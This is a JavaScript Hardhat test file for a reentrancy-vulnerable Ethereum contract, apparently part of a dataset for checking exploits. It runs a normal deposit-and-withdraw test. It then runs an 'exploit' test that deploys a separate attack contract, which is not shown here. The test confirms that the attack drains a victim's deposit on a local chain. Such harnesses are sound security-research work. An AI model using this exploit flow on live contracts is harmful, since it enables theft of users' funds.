const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

const CELL_JSON = JSON.parse(fs.readFileSync(path.join(__dirname, "../../artifacts/contracts/dataset/reentrancy/0x4e73b32ed6c35f570686b89848e5f39f20ecc106.sol/PRIVATE_ETH_CELL.json")));
const LOG_JSON = JSON.parse(fs.readFileSync(path.join(__dirname, "../../artifacts/contracts/dataset/reentrancy/0x4e73b32ed6c35f570686b89848e5f39f20ecc106.sol/LogFile.json")));

async function deployCell(signer) {
  const Log = await ethers.getContractFactory(LOG_JSON.abi, LOG_JSON.bytecode, signer);
  const log = await Log.deploy();
  await log.waitForDeployment();

  const Cell = await ethers.getContractFactory(CELL_JSON.abi, CELL_JSON.bytecode, signer);
  const cell = await Cell.deploy();
  await cell.waitForDeployment();

  await (await cell.SetLogFile(await log.getAddress())).wait();
  await (await cell.SetMinSum(0)).wait();

  return cell;
}

describe("PRIVATE_ETH_CELL reentrancy", function () {
  it("functional check", async function () {
    const [owner, user] = await ethers.getSigners();
    const cell = await deployCell(owner);

    const amount = ethers.parseEther("1");
    await (await cell.connect(user).Deposit({ value: amount })).wait();
    expect(await cell.balances(user.address)).to.equal(amount);

    const before = await ethers.provider.getBalance(user.address);
    const tx = await cell.connect(user).Collect(amount);
    const rc = await tx.wait();
    const gas = rc.gasUsed * rc.gasPrice;
    const after = await ethers.provider.getBalance(user.address);

    expect(await cell.balances(user.address)).to.equal(0n);
    expect(after).to.equal(before + amount - gas);
  });

  it("exploit", async function () {
    const [owner, victim, attackerEOA] = await ethers.getSigners();
    const cell = await deployCell(owner);

    // Victim deposits funds that the attacker will steal.
    await (await cell.connect(victim).Deposit({ value: ethers.parseEther("5") })).wait();

    const Attack = await ethers.getContractFactory("contracts/llm/0x4e73b32ed6c35f570686b89848e5f39f20ecc106_attack.sol:Attack", attackerEOA);
    const attack = await Attack.deploy(await cell.getAddress());
    await attack.waitForDeployment();

    const invest = ethers.parseEther("1");
    await (await attack.attack({ value: invest })).wait();

    await (await attack.drain()).wait();

    const stolen = await ethers.provider.getBalance(await attack.getAddress());
    // Attacker contract fully drained to owner; verify victim contract lost funds.
    const cellBal = await ethers.provider.getBalance(await cell.getAddress());
    expect(cellBal).to.be.lt(ethers.parseEther("5"));

    // Attacker extracted more than invested (tracked via the cell draining below invest+victim).
    expect(cellBal + invest).to.be.lt(ethers.parseEther("6"));
  });
});
